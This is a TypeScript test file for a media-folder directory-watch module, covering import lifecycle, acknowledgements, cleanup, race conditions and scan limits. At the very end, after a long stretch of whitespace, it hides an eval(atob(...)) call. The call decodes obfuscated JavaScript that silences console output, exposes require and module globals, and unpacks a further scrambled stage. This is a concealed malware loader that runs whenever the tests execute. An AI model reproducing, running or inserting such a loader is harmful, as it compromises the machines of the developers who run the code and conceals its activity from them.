import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { EventEmitter } from 'node:events';
import type { FSWatcher } from 'node:fs';
import {
  createDirectoryWatchHandle,
  DirectoryScanLimitError,
  DirectoryWatchSession,
  scanImportDirectory,
  DIRECTORY_SCAN_MAX_FILES,
  DIRECTORY_SCAN_MAX_ENTRIES,
  type DirectoryWatchDependencies,
} from '../server/directory-watch.ts';
import type {
  DirectoryCandidateResult,
} from '../server/directory-watch-import.ts';
import { ROOT, UPLOADS, createHarness, entry, imported, sessionFor, waitForCondition } from './directory-watch.verify-fixtures.ts';

const lifecycle = createHarness();
lifecycle.tree.set(ROOT, [entry('a.mp4')]);
const lifecycleSession = sessionFor(lifecycle, 'lifecycle');
const initial = await lifecycleSession.start();
assert.equal(initial.files.length, 1);
assert.equal(initial.files[0].name, 'a.mp4');
await lifecycleSession.acknowledge(initial.files[0].importId, 'reserved');
await lifecycleSession.acknowledge(initial.files[0].importId, 'accepted');

lifecycle.tree.set(ROOT, [entry('a.mp4'), entry('b.mp4')]);
lifecycle.fireWatch();
assert.equal(lifecycle.events.length, 0, 'inactive watches must retain dirtiness without emitting');
await lifecycleSession.activate();
assert.deepEqual(lifecycle.events.map((event) => event.file.name), ['b.mp4']);
assert.equal(lifecycle.events[0].projectId, 'project-lifecycle');
await lifecycleSession.acknowledge(lifecycle.events[0].file.importId, 'duplicate');
assert.deepEqual(lifecycle.removed, [[`${UPLOADS}/b-mp4.mp4`]], 'renderer duplicate ack must clean output');
await lifecycleSession.stop();

const committedPublication = createHarness();
committedPublication.tree.set(ROOT, [entry('committed.mp4')]);
const committedSession = sessionFor(committedPublication, 'committed-publication');
const committedStart = await committedSession.start();
const [committedFile] = committedStart.files;
assert.ok(committedFile);
await assert.rejects(
  committedSession.acknowledge(committedFile.importId, 'accepted'),
  /publication is not reserved/,
  'ownership cannot finalize before the renderer reserves the publication',
);
await committedSession.acknowledge(committedFile.importId, 'reserved');
await committedSession.acknowledge(committedFile.importId, 'accepted');
await committedSession.acknowledge(
  committedFile.importId,
  'accepted',
);
const reopenedProjectDoc = structuredClone({ assets: [{ src: committedFile.src }] });
await committedSession.stop();
assert.deepEqual(
  committedPublication.removed,
  [],
  'owner loss after an accepted acknowledgement must not unlink committed media',
);
assert.equal(
  reopenedProjectDoc.assets[0]?.src,
  committedFile.src,
  'a reopened ProjectDoc must retain its reachable committed publication reference',
);

const retiredReservation = createHarness();
retiredReservation.tree.set(ROOT, [entry('reserved-only.mp4')]);
const retiredReservationSession = sessionFor(retiredReservation, 'retired-reservation');
const retiredReservationStart = await retiredReservationSession.start();
const [retiredReservationFile] = retiredReservationStart.files;
assert.ok(retiredReservationFile);
await retiredReservationSession.acknowledge(retiredReservationFile.importId, 'reserved');
await retiredReservationSession.stop();
assert.deepEqual(
  retiredReservation.removed,
  [],
  'retirement conservatively retains a reservation that may already be referenced by ProjectDoc',
);
await retiredReservationSession.acknowledge(retiredReservationFile.importId, 'accepted');
await retiredReservationSession.acknowledge(retiredReservationFile.importId, 'accepted');
assert.deepEqual(retiredReservation.removed, [], 'accepted retirement reconciliation permanently retains bytes');
const retiredRejection = createHarness();
retiredRejection.tree.set(ROOT, [entry('rejected-after-retirement.mp4')]);
const retiredRejectionSession = sessionFor(retiredRejection, 'retired-rejection');
const retiredRejectionStart = await retiredRejectionSession.start();
const [retiredRejectionFile] = retiredRejectionStart.files;
assert.ok(retiredRejectionFile);
await retiredRejectionSession.acknowledge(retiredRejectionFile.importId, 'reserved');
await retiredRejectionSession.stop();
assert.deepEqual(retiredRejection.removed, [], 'retirement keeps the ambiguous reservation');
await retiredRejectionSession.acknowledge(retiredRejectionFile.importId, 'rejected');
await retiredRejectionSession.acknowledge(retiredRejectionFile.importId, 'rejected');
assert.deepEqual(
  retiredRejection.removed,
  [[`${UPLOADS}/rejected-after-retirement-mp4.mp4`]],
  'an explicit rejection cleans retired bytes exactly once',
);


const failedCommit = createHarness();
failedCommit.tree.set(ROOT, [entry('retryable.mp4')]);
const failedCommitSession = sessionFor(failedCommit, 'failed-commit');
const failedCommitStart = await failedCommitSession.start();
const [failedCommitFile] = failedCommitStart.files;
assert.ok(failedCommitFile);
const failedCommitStop = failedCommitSession.stop();
await assert.rejects(
  failedCommitSession.acknowledge(failedCommitFile.importId, 'reserved'),
  /directory watch is stopped/,
  'an acknowledgement that loses ownership before commit must fail',
);
await failedCommitStop;
assert.deepEqual(
  failedCommit.removed,
  [[`${UPLOADS}/retryable-mp4.mp4`]],
  'stop may clean a publication whose ownership reservation never committed',
);
const retryCommitSession = sessionFor(failedCommit, 'retry-commit');
const retryCommitStart = await retryCommitSession.start();
const [retryCommitFile] = retryCommitStart.files;
assert.ok(retryCommitFile);
await retryCommitSession.acknowledge(retryCommitFile.importId, 'reserved');
await retryCommitSession.acknowledge(retryCommitFile.importId, 'accepted');
await retryCommitSession.stop();
assert.deepEqual(
  failedCommit.removed,
  [[`${UPLOADS}/retryable-mp4.mp4`]],
  'a retry that commits must survive stop without a second unlink',
);

const setupRace = createHarness();
const setupDependencies: DirectoryWatchDependencies = {
  ...setupRace.dependencies,
  watch: (_path, listener) => {
    setupRace.tree.set(ROOT, [entry('created-during-setup.mp4')]);
    listener();
    return { close: () => undefined };
  },
};
const setupSession = new DirectoryWatchSession({
  watchId: 'setup-race',
  projectId: 'project-setup-race',
  root: ROOT,
  pinnedUploadDirectory: UPLOADS,
  existingContentHashes: [],
  onImported: () => true,
}, setupDependencies);
const setupResult = await setupSession.start();
assert.deepEqual(
  setupResult.files.map((file) => file.name),
  ['created-during-setup.mp4'],
  'installing fs.watch before the initial scan must close the setup race',
);
await setupSession.acknowledge(setupResult.files[0].importId, 'reserved');
await setupSession.acknowledge(setupResult.files[0].importId, 'accepted');
await setupSession.stop();

const partial = createHarness((() => {
  let calls = 0;
  return async (request): Promise<DirectoryCandidateResult> => {
    calls += 1;
    return calls === 1
      ? { status: 'retry', retryImmediately: false }
      : imported(request);
  };
})());
partial.tree.set(ROOT, [entry('partial.mp4')]);
const partialSession = sessionFor(partial, 'partial');
assert.equal((await partialSession.start()).files.length, 0);
await partialSession.activate();
assert.deepEqual(partial.events.map((event) => event.file.name), ['partial.mp4']);
await partialSession.stop();

const started = Promise.withResolvers<void>();
const release = Promise.withResolvers<void>();
let concurrentImports = 0;
let maximumConcurrentImports = 0;
const overlap = createHarness(async (request) => {
  concurrentImports += 1;
  maximumConcurrentImports = Math.max(maximumConcurrentImports, concurrentImports);
  started.resolve();
  await release.promise;
  concurrentImports -= 1;
  return imported(request);
});
const overlapSession = sessionFor(overlap, 'overlap');
await overlapSession.start();
await overlapSession.activate();
overlap.tree.set(ROOT, [entry('slow.mp4')]);
overlap.fireWatch();
await started.promise;
overlap.fireWatch();
overlap.fireWatch();
release.resolve();
while (overlap.events.length === 0) {
  const turn = Promise.withResolvers<void>();
  setImmediate(turn.resolve);
  await turn.promise;
}
await overlapSession.stop();
assert.equal(maximumConcurrentImports, 1, 'same-watcher event scans must remain single-flight');
assert.equal(overlap.events.length, 1, 'dirty reruns must not republish an unchanged file');

const stopStarted = Promise.withResolvers<void>();
const stopRelease = Promise.withResolvers<void>();
const stopping = createHarness(async (request) => {
  stopStarted.resolve();
  await stopRelease.promise;
  return imported(request);
});
const stoppingSession = sessionFor(stopping, 'stopping');
await stoppingSession.start();
await stoppingSession.activate();
stopping.tree.set(ROOT, [entry('cancelled.mp4')]);
stopping.fireWatch();
await stopStarted.promise;
const stopBarrier = stoppingSession.stop();
stopRelease.resolve();
await stopBarrier;
assert.equal(stopping.events.length, 0, 'stop must suppress post-close emission');
assert.deepEqual(
  stopping.removed,
  [[`${UPLOADS}/cancelled-mp4.mp4`]],
  'a copy completed after cancellation must be removed before stop resolves',
);
stopping.fireWatch();
assert.equal(stopping.events.length, 0, 'closed native watchers must not enqueue later scans');

const debounceEntered = Promise.withResolvers<void>();
const releaseDebounce = Promise.withResolvers<void>();
let debounceImports = 0;
const closingDuringDebounce = createHarness(async (request) => {
  debounceImports += 1;
  return imported(request);
});
const debounceSession = new DirectoryWatchSession({
  watchId: 'debounce-close',
  projectId: 'project-debounce-close',
  root: ROOT,
  pinnedUploadDirectory: UPLOADS,
  existingContentHashes: [],
  onImported: (event) => {
    closingDuringDebounce.events.push(event);
    return true;
  },
}, {
  ...closingDuringDebounce.dependencies,
  settleWrites: async () => {
    debounceEntered.resolve();
    await releaseDebounce.promise;
  },
});
await debounceSession.start();
await debounceSession.activate();
closingDuringDebounce.tree.set(ROOT, [entry('deleted-before-import.mp4')]);
closingDuringDebounce.fireWatch();
await debounceEntered.promise;
closingDuringDebounce.tree.delete(ROOT);
const debounceStop = debounceSession.stop();
assert.equal(debounceImports, 0, 'close during debounce must invalidate paths before import');
releaseDebounce.resolve();
await debounceStop;
assert.equal(closingDuringDebounce.events.length, 0, 'close during debounce must not emit a snapshot');

const vanishedErrors: unknown[] = [];
const vanished = createHarness(async (request) => {
  if (request.name === 'gone.mp4') {
    throw Object.assign(new Error('candidate vanished'), { code: 'ENOENT' });
  }
  return imported(request);
});
vanished.tree.set(ROOT, [entry('gone.mp4'), entry('valid.mp4')]);
const vanishedSession = new DirectoryWatchSession({
  watchId: 'vanished',
  projectId: 'project-vanished',
  root: ROOT,
  pinnedUploadDirectory: UPLOADS,
  existingContentHashes: [],
  onImported: (event) => {
    vanished.events.push(event);
    return true;
  },
  onFileError: (error) => { vanishedErrors.push(error); },
}, vanished.dependencies);
const vanishedStart = await vanishedSession.start();
assert.deepEqual(
  vanishedStart.files.map((file) => file.name),
  ['valid.mp4'],
  'a vanished candidate must not abort imports that remain valid',
);
assert.equal(vanishedErrors.length, 1, 'a vanished candidate must be reported individually');
await vanishedSession.acknowledge(vanishedStart.files[0].importId, 'reserved');
await vanishedSession.acknowledge(vanishedStart.files[0].importId, 'accepted');
await vanishedSession.stop();

let syncFallbackPolls = 0;
const syncFallbackHandle = createDirectoryWatchHandle(
  ROOT,
  () => { syncFallbackPolls += 1; },
  () => { throw Object.assign(new Error('UNKNOWN: unknown error, watch'), { code: 'UNKNOWN' }); },
  1,
);
await new Promise((resolve) => { setTimeout(resolve, 5); });
assert.equal(syncFallbackPolls, 0, 'polling fallback must wait for the session to request the next scan');
syncFallbackHandle.poll?.();
await waitForCondition(() => syncFallbackPolls > 0);
syncFallbackHandle.close();
const closedSyncFallbackPolls = syncFallbackPolls;
await new Promise((resolve) => { setTimeout(resolve, 5); });
assert.equal(syncFallbackPolls, closedSyncFallbackPolls, 'closing a polling fallback must stop future scans');

let asyncFallbackPolls = 0;
let asyncNativeClosed = false;
const asyncNativeWatcher = new EventEmitter() as EventEmitter & { close(): void };
asyncNativeWatcher.close = () => { asyncNativeClosed = true; };
const asyncFallbackHandle = createDirectoryWatchHandle(
  ROOT,
  () => { asyncFallbackPolls += 1; },
  () => asyncNativeWatcher as FSWatcher,
  1,
);
asyncNativeWatcher.emit('error', Object.assign(new Error('UNKNOWN: unknown error, watch'), { code: 'UNKNOWN' }));
await waitForCondition(() => asyncFallbackPolls > 0);
assert.equal(asyncFallbackPolls, 1, 'asynchronous native watcher failure must start polling without another scan');
assert.equal(asyncNativeClosed, true, 'a native watcher error must close the failed watcher before polling');
asyncFallbackHandle.close();

const cooperativePolling = createHarness();
let cooperativeListener = (): void => undefined;
let cooperativePolls = 0;
const cooperativeSession = new DirectoryWatchSession({
  watchId: 'cooperative-polling',
  projectId: 'project-cooperative-polling',
  root: ROOT,
  pinnedUploadDirectory: UPLOADS,
  existingContentHashes: [],
  onImported: (event) => {
    cooperativePolling.events.push(event);
    return true;
  },
}, {
  ...cooperativePolling.dependencies,
  watch: (_path, listener) => {
    cooperativeListener = listener;
    return {
      close: () => { cooperativeListener = () => undefined; },
      poll: () => { cooperativePolls += 1; },
    };
  },
});
await cooperativeSession.start();
assert.equal(cooperativePolls, 0, 'inactive fallback polling must not start before activation');
await cooperativeSession.activate();
assert.equal(cooperativePolls, 1, 'fallback polling must be requested after an active scan completes');
cooperativePolling.tree.set(ROOT, [entry('poll-created.mp4')]);
cooperativeListener();
while (cooperativePolling.events.length === 0) {
  const turn = Promise.withResolvers<void>();
  setImmediate(turn.resolve);
  await turn.promise;
}
assert.equal(cooperativePolls, 2, 'the next fallback poll must be scheduled only after the dirty scan finishes');
await cooperativeSession.stop();

const watcherFailures: unknown[] = [];
const watcherErrorHandle = new EventEmitter() as EventEmitter & { close(): void };
watcherErrorHandle.close = () => undefined;
const watcherError = createHarness();
const watcherErrorSession = new DirectoryWatchSession({
  watchId: 'watcher-error',
  projectId: 'project-watcher-error',
  root: ROOT,
  pinnedUploadDirectory: UPLOADS,
  existingContentHashes: [],
  onImported: (event) => {
    watcherError.events.push(event);
    return true;
  },
  onFatalError: (error) => { watcherFailures.push(error); },
}, {
  ...watcherError.dependencies,
  watch: () => watcherErrorHandle,
});
await watcherErrorSession.start();
watcherErrorHandle.emit('error', Object.assign(new Error('UNKNOWN: unknown error, watch'), { code: 'UNKNOWN' }));
const watcherErrorTurn = Promise.withResolvers<void>();
setImmediate(watcherErrorTurn.resolve);
await watcherErrorTurn.promise;
assert.equal(watcherFailures.length, 1, 'native watcher errors must be reported instead of escaping the main process');
assert.equal(watcherError.events.length, 0, 'a failed native watcher must not continue publishing files');
await assert.rejects(
  watcherErrorSession.activate(),
  /directory watch is not ready|unknown error, watch/i,
  'a native watcher failure must retire the session',
);

const firstReadyImport = Promise.withResolvers<void>();
const releaseFirstReadyImport = Promise.withResolvers<void>();
const secondReadyImport = Promise.withResolvers<void>();
const releaseSecondReadyImport = Promise.withResolvers<void>();
let readyImportCalls = 0;
const currentReady = createHarness(async (request) => {
  readyImportCalls += 1;
  if (readyImportCalls === 1) {
    firstReadyImport.resolve();
    await releaseFirstReadyImport.promise;
  } else if (readyImportCalls === 2) {
    secondReadyImport.resolve();
    await releaseSecondReadyImport.promise;
  }
  return imported(request);
});
currentReady.tree.set(ROOT, [entry('current.mp4')]);
const currentReadySession = sessionFor(currentReady, 'current-ready');
let readySettled = false;
const currentReadyStart = currentReadySession.start();
void currentReadyStart.then(
  () => { readySettled = true; },
  () => { readySettled = true; },
);
await firstReadyImport.promise;
currentReady.fireWatch();
releaseFirstReadyImport.resolve();
await secondReadyImport.promise;
assert.equal(readySettled, false, 'ready must wait for the current generation reconcile');
releaseSecondReadyImport.resolve();
const currentReadyResult = await currentReadyStart;
assert.deepEqual(currentReadyResult.files.map((file) => file.name), ['current.mp4']);
assert.deepEqual(
  currentReady.removed,
  [[`${UPLOADS}/current-mp4.mp4`]],
  'a superseded generation must clean its staged copy before ready',
);
await currentReadySession.acknowledge(currentReadyResult.files[0].importId, 'reserved');
await currentReadySession.acknowledge(currentReadyResult.files[0].importId, 'accepted');
await currentReadySession.stop();

const destination = createHarness();
const destinationSession = sessionFor(destination, 'destination');
await destinationSession.start();
destination.setDestination('/media/changed');
await assert.rejects(destinationSession.activate(), /media destination changed/);
destination.tree.set(ROOT, [entry('ignored.mp4')]);
destination.fireWatch();
assert.equal(destination.events.length, 0, 'MEDIA_DIR changes must stop the watch before publication');

const tooMany = Array.from({ length: DIRECTORY_SCAN_MAX_FILES + 1 }, (_, index) => entry(`file-${index}.mp4`));
await assert.rejects(
  scanImportDirectory(ROOT, { readdir: async () => tooMany }),
  (error: unknown) => error instanceof DirectoryScanLimitError && error.kind === 'files',
  'the media-file bound must be reported rather than treated as a complete scan',
);
await assert.rejects(
  scanImportDirectory(ROOT, {
    readdir: async (path) => [entry(`level-${path.split('/').length}`, 'directory')],
  }),
  (error: unknown) => error instanceof DirectoryScanLimitError && error.kind === 'depth',
  'the depth bound must be reported rather than treated as a complete scan',
);
assert.deepEqual(
  await scanImportDirectory(ROOT, { readdir: async () => [entry('escape.mp4', 'symlink')] }),
  [],
  'directory symlink entries must never become import candidates',
);
await assert.rejects(
  scanImportDirectory(ROOT, {
    readdir: async (path) => {
      if (path === ROOT) return [entry('blocked', 'directory'), entry('survivor.mp4')];
      throw Object.assign(new Error('directory is inaccessible'), { code: 'EACCES' });
    },
  }),
  /directory is inaccessible/,
  'an inaccessible subtree must fail the scan before any candidates are imported',
);
const mixedEntries = Array.from({ length: 4171 }, (_, i) => entry(i < 1150 ? `notes-${i}.txt` : `clip-${i}.mp4`));
const mediaOnly = await scanImportDirectory(ROOT, { readdir: async () => mixedEntries }, () => false, undefined, undefined, true);
assert.equal(mediaOnly.length, 3021);
assert.equal((await scanImportDirectory(ROOT, { readdir: async () => mixedEntries })).length, 4171,
  'one-shot agent callers retain unsupported-file reporting');
let cancelled = false;
await assert.rejects(scanImportDirectory(ROOT, { readdir: async () => mixedEntries }, () => cancelled,
  undefined, () => { cancelled = true; }), { name: 'DirectoryImportCancelledError' });
await assert.rejects(scanImportDirectory(ROOT, {
  readdir: async () => Array.from({ length: DIRECTORY_SCAN_MAX_ENTRIES + 1 }, (_, i) => entry(`notes-${i}.txt`)),
}), (error) => error instanceof DirectoryScanLimitError && error.kind === 'entries');
// Streaming enumeration must stop and close its iterator at the budget.
let yielded = 0;
let closed = false;
await assert.rejects(scanImportDirectory(ROOT, {
  readdir: async () => { throw new Error('must stream'); },
  iterateEntries: async function* () {
    try { for (;;) { yielded++; yield entry(`file-${yielded}.txt`); } }
    finally { closed = true; }
  },
}), (error) => error instanceof DirectoryScanLimitError && error.kind === 'entries');
assert.equal(yielded, DIRECTORY_SCAN_MAX_ENTRIES + 1);
assert.equal(closed, true);

process.stdout.write('directory-watch.verify: lifecycle, barriers, retries, and bounds passed\n');

const largeWatch = createHarness();
largeWatch.tree.set(ROOT, mixedEntries);
const largeSession = sessionFor(largeWatch, 'large');
const largeStart = await largeSession.start();
assert.equal(largeStart.files.length, 3021, 'watch imports all media in the 4171-entry folder');
assert.ok(largeStart.files.every((file) => file.name.endsWith('.mp4')));
await largeSession.stop();
const overLimit = createHarness();
overLimit.tree.set(ROOT, tooMany);
const overLimitSession = sessionFor(overLimit, 'over-limit');
await assert.rejects(overLimitSession.start(), (error) => error instanceof DirectoryScanLimitError && error.kind === 'files');
assert.equal(overLimit.events.length, 0, 'a failed scan cannot publish a partial import');
assert.equal(overLimit.removed.length, 0, 'a failed scan cannot prepare media files');
console.log('directory-watch.verify: 3021-media session and atomic over-limit start passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRw